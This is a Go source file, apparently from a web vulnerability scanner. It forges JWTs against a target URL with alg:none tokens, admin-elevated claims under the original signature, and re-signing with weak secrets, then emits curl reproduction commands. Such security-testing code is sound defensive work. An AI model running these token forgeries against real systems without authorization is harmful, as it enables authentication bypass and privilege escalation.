package native

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/BhargavPalan/Fal-X/internal/graph"
	"github.com/BhargavPalan/Fal-X/internal/sources"
)

// sessionJWTForTamper returns the token to try to forge: the Authorization
// header token when present, otherwise the first JWT in the response body.
func sessionJWTForTamper(ctx context.Context, body []byte) string {
	if env := sources.EnvFromContext(ctx); env.Auth != nil {
		if auth := strings.TrimSpace(env.Auth.Header("Authorization")); strings.HasPrefix(strings.ToLower(auth), "bearer ") {
			if tok := strings.TrimSpace(auth[len("Bearer "):]); jwtRe.MatchString(tok) {
				return tok
			}
		}
	}
	if tokens := jwtRe.FindAllString(string(body), -1); len(tokens) > 0 {
		return tokens[0]
	}
	return ""
}

// checkJWTTamper tries forged variants of a captured session token against the
// current protected URL and reports only when the target serves the same
// authenticated response: a signature-stripped alg:none token, a role-elevated
// token with the original signature, or a token re-signed with a weak secret.
func (w *WebVuln) checkJWTTamper(ctx context.Context, u *url.URL, baseBody []byte, baseStatus int, sink sources.Sink, self graph.Ref) {
	if baseStatus < 200 || baseStatus >= 300 || looksLikeAuthGate(baseBody) {
		return
	}
	token := sessionJWTForTamper(ctx, baseBody)
	if token == "" {
		return
	}
	_, payload, alg, ok := decodeJWT(token)
	if !ok || strings.EqualFold(alg, "none") {
		return
	}
	if !w.extraOnce("jwt-tamper:" + u.String()) {
		return
	}
	parts := strings.Split(token, ".")
	origHeader := parts[0]
	origSig := parts[2]

	elevated := elevateJWTClaims(payload)

	noneHeader, _ := json.Marshal(map[string]any{"alg": "none", "typ": "JWT"})
	noneToken := base64.RawURLEncoding.EncodeToString(noneHeader) + "." + encodeJWTSegment(elevated) + "."
	if w.jwtAccepted(ctx, u.String(), baseBody, noneToken) {
		recordWebFinding(sink, self, "high jwt-alg-none-accepted", "jwt_alg_none",
			"alg:none token with elevated claims accepted on "+u.String(),
			"curl -sSk -H 'Authorization: Bearer "+noneToken+"' '"+u.String()+"'", 0.9)
		return
	}

	tampered := origHeader + "." + encodeJWTSegment(elevated) + "." + origSig
	if w.jwtAccepted(ctx, u.String(), baseBody, tampered) {
		recordWebFinding(sink, self, "high jwt-tamper-accepted", "jwt_tamper",
			"role-elevated token with the original signature accepted on "+u.String(),
			"curl -sSk -H 'Authorization: Bearer "+tampered+"' '"+u.String()+"'", 0.9)
		return
	}

	if secret, ok := weakJWTSecret(token, alg); ok {
		forged, signed := signJWTWithSecret(origHeader, elevated, alg, secret)
		if signed && w.jwtAccepted(ctx, u.String(), baseBody, forged) {
			recordWebFinding(sink, self, "high jwt-tamper-accepted", "jwt_tamper",
				"token re-signed with weak "+alg+" secret and elevated claims accepted on "+u.String(),
				"curl -sSk -H 'Authorization: Bearer "+forged+"' '"+u.String()+"'", 0.95)
			return
		}
	}
}

func elevateJWTClaims(payload map[string]any) map[string]any {
	out := map[string]any{}
	for k, v := range payload {
		out[k] = v
	}
	out["role"] = "admin"
	out["admin"] = true
	out["isAdmin"] = true
	out["is_admin"] = true
	return out
}

func encodeJWTSegment(v any) string {
	raw, _ := json.Marshal(v)
	return base64.RawURLEncoding.EncodeToString(raw)
}

func signJWTWithSecret(headerSeg string, claims map[string]any, alg, secret string) (string, bool) {
	signingInput := headerSeg + "." + encodeJWTSegment(claims)
	var newHash func() []byte
	switch alg {
	case "HS384":
		newHash = func() []byte {
			m := hmac.New(sha512.New384, []byte(secret))
			_, _ = m.Write([]byte(signingInput))
			return m.Sum(nil)
		}
	case "HS512":
		newHash = func() []byte {
			m := hmac.New(sha512.New, []byte(secret))
			_, _ = m.Write([]byte(signingInput))
			return m.Sum(nil)
		}
	case "HS256":
		newHash = func() []byte {
			m := hmac.New(sha256.New, []byte(secret))
			_, _ = m.Write([]byte(signingInput))
			return m.Sum(nil)
		}
	default:
		return "", false
	}
	return signingInput + "." + base64.RawURLEncoding.EncodeToString(newHash()), true
}

func (w *WebVuln) jwtAccepted(ctx context.Context, rawURL string, baseBody []byte, token string) bool {
	reqCtx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(reqCtx, http.MethodGet, rawURL, nil)
	if err != nil {
		return false
	}
	req.Header.Set("User-Agent", "fal-x")
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := w.Client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return false
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, maxVulnBody))
	if len(bytes.TrimSpace(body)) == 0 || looksLikeAuthGate(body) {
		return false
	}
	ct := strings.ToLower(resp.Header.Get("Content-Type"))
	tb, fb := bytes.TrimSpace(baseBody), bytes.TrimSpace(body)
	if bytes.Equal(tb, fb) {
		return true
	}
	if ta, tb2 := pageTitle(tb), pageTitle(fb); ta != "" && ta == tb2 {
		return true
	}
	if strings.Contains(ct, "json") || (bytes.HasPrefix(tb, []byte("{")) && bytes.HasPrefix(fb, []byte("{"))) {
		diff := len(tb) - len(fb)
		if diff < 0 {
			diff = -diff
		}
		if diff <= len(tb)/10+16 {
			return true
		}
	}
	return false
}
